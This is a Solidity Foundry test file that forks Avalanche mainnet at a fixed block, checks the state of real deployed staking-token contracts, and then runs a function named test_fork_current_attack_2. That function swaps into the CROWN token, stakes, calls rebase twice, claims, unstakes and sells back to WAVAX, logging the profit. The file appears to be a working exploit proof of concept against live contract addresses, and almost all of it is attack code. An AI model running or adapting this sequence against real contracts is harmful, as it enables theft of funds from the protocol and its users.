// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address account, uint256 newBalance) external;
    function envString(string calldata) external view returns (string memory);
}
interface IERC20P {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IWAVAXP is IERC20P { function deposit() external payable; function withdraw(uint256) external; }
interface IUniPairP is IERC20P {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}
interface IE2P is IERC20P { function circulatingSupply() external view returns (uint256); function index() external view returns (uint256); }
interface IE3P {
    function epoch() external view returns (uint256,uint256,uint32,uint32);
    function contractBalance() external view returns (uint256);
    function stake(uint256, address) external returns (bool);
    function rebase() external;
    function claim(address) external;
    function unstake(uint256, bool) external;
}
interface IT2P { function excessReserves() external view returns (uint256); }
interface IDCP { function nextEpochTime() external view returns (uint32); }

contract MidasPreflightTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20P constant CROWN = IERC20P(0x39912D83acb4A373321387300f4FBE88Aa5d6F14);
    IE2P constant E2 = IE2P(0xeef736feFC77B9a49C6e6200FCf74BFc074a5080);
    IE3P constant E3 = IE3P(0xE752ED6e6e7aab8DF272804c6EdC242056dFB5E1);
    IT2P constant T2 = IT2P(0x6D9Cfb705C7b7A5ca1C4565A47Fa1b26FC1bE3d0);
    IDCP constant DC = IDCP(0xE4631790249Be4Db1AE8905b4144c85D80BA56e2);
    IWAVAXP constant WAVAX = IWAVAXP(0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7);
    IERC20P constant MIM = IERC20P(0x130966628846BFd36ff31a822705796e8cb8C18D);
    IUniPairP constant PAIR_CM = IUniPairP(0x089a9BF16453b519Fab02e40d143C0dcF9083778);
    IUniPairP constant PAIR_WM = IUniPairP(0x781655d802670bbA3c89aeBaaEa59D3182fD755D);
    IUniPairP constant PAIR_CW = IUniPairP(0x9e551aC80b25b30395093E66A4581F77ebF309f9);

    event log_named_uint(string key, uint256 val);
    function setUp() public {
        vm.createSelectFork(vm.envString("RPC_URL"), 104491238);
    }
    function test_preflight_state() public {
        require(block.chainid == 43114, "chain");
        require(CROWN.decimals() == 9, "crown decimals");
        require(CROWN.totalSupply() == 2476282773613952, "crown supply");
        require(E2.circulatingSupply() == 1, "e2 circ");
        require(CROWN.balanceOf(address(E3)) == 14769082148791, "e3 bal");
        require(T2.excessReserves() == 1006291530644453171, "excess");
        (uint num,uint dist,uint32 len,uint32 endTime) = E3.epoch();
        require(num == 5 && dist == 14769082148790 && len == 28800 && endTime == 1642075200, "epoch");
        require(DC.nextEpochTime() == 1642075200, "dc time");
        (uint112 m0,uint112 c0,) = PAIR_CM.getReserves();
        require(m0 == 6635415356927275205 && c0 == 39593953772795, "pair cm");
        (uint112 wm0,uint112 wm1,) = PAIR_WM.getReserves();
        require(wm0 == 1977320337918352419483273 && wm1 == 4640190526983910247963, "pair wm");
        emit log_named_uint("preflight_block", block.number);
        emit log_named_uint("crown_supply", CROWN.totalSupply());
        emit log_named_uint("e3_crown_balance", CROWN.balanceOf(address(E3)));
        emit log_named_uint("total_exit_mim_side", m0);
    }
    function test_fork_current_attack_2() public {
        vm.deal(address(this), 1 ether);
        WAVAX.deposit{value: 0.0001 ether}();
        uint256 wavaxIn = 0.0001 ether;
        WAVAX.transfer(address(PAIR_WM), wavaxIn);
        (uint112 m0,uint112 w0,) = PAIR_WM.getReserves();
        uint256 aw = wavaxIn * 997;
        uint256 mimOut = (uint256(m0) * aw) / (uint256(w0) * 1000 + aw);
        PAIR_WM.swap(mimOut, 0, address(this), hex"");
        MIM.transfer(address(PAIR_CM), mimOut);
        (uint112 cm0,uint112 c1,) = PAIR_CM.getReserves();
        uint256 aw2 = mimOut * 997;
        uint256 crownOut = (uint256(c1) * aw2) / (uint256(cm0) * 1000 + aw2);
        PAIR_CM.swap(0, crownOut, address(this), hex"");
        CROWN.approve(address(E3), type(uint256).max);
        E3.stake(crownOut, address(this));
        E3.rebase(); E3.rebase();
        E3.claim(address(this));
        uint256 scr = E2.balanceOf(address(this));
        E2.approve(address(E3), type(uint256).max);
        E3.unstake(scr, false);
        uint256 crownNow = CROWN.balanceOf(address(this));
        CROWN.transfer(address(PAIR_CM), crownNow);
        (uint112 pm0,uint112 pc1,) = PAIR_CM.getReserves();
        uint256 bal = CROWN.balanceOf(address(PAIR_CM));
        uint256 amtIn = bal - uint256(pc1);
        uint256 aw3 = amtIn * 997;
        uint256 mimOut2 = (uint256(pm0) * aw3) / (uint256(pc1) * 1000 + aw3);
        PAIR_CM.swap(mimOut2, 0, address(this), hex"");
        uint256 mimNow = MIM.balanceOf(address(this));
        MIM.transfer(address(PAIR_WM), mimNow);
        (uint112 qm0,uint112 qw1,) = PAIR_WM.getReserves();
        uint256 balM = MIM.balanceOf(address(PAIR_WM));
        uint256 amtInM = balM - uint256(qm0);
        uint256 aw4 = amtInM * 997;
        uint256 wavaxOut = (uint256(qw1) * aw4) / (uint256(qm0) * 1000 + aw4);
        PAIR_WM.swap(0, wavaxOut, address(this), hex"");
        emit log_named_uint("wavax_out_pre_gas", WAVAX.balanceOf(address(this)));
        emit log_named_uint("wavax_seed", wavaxIn);
    }
}
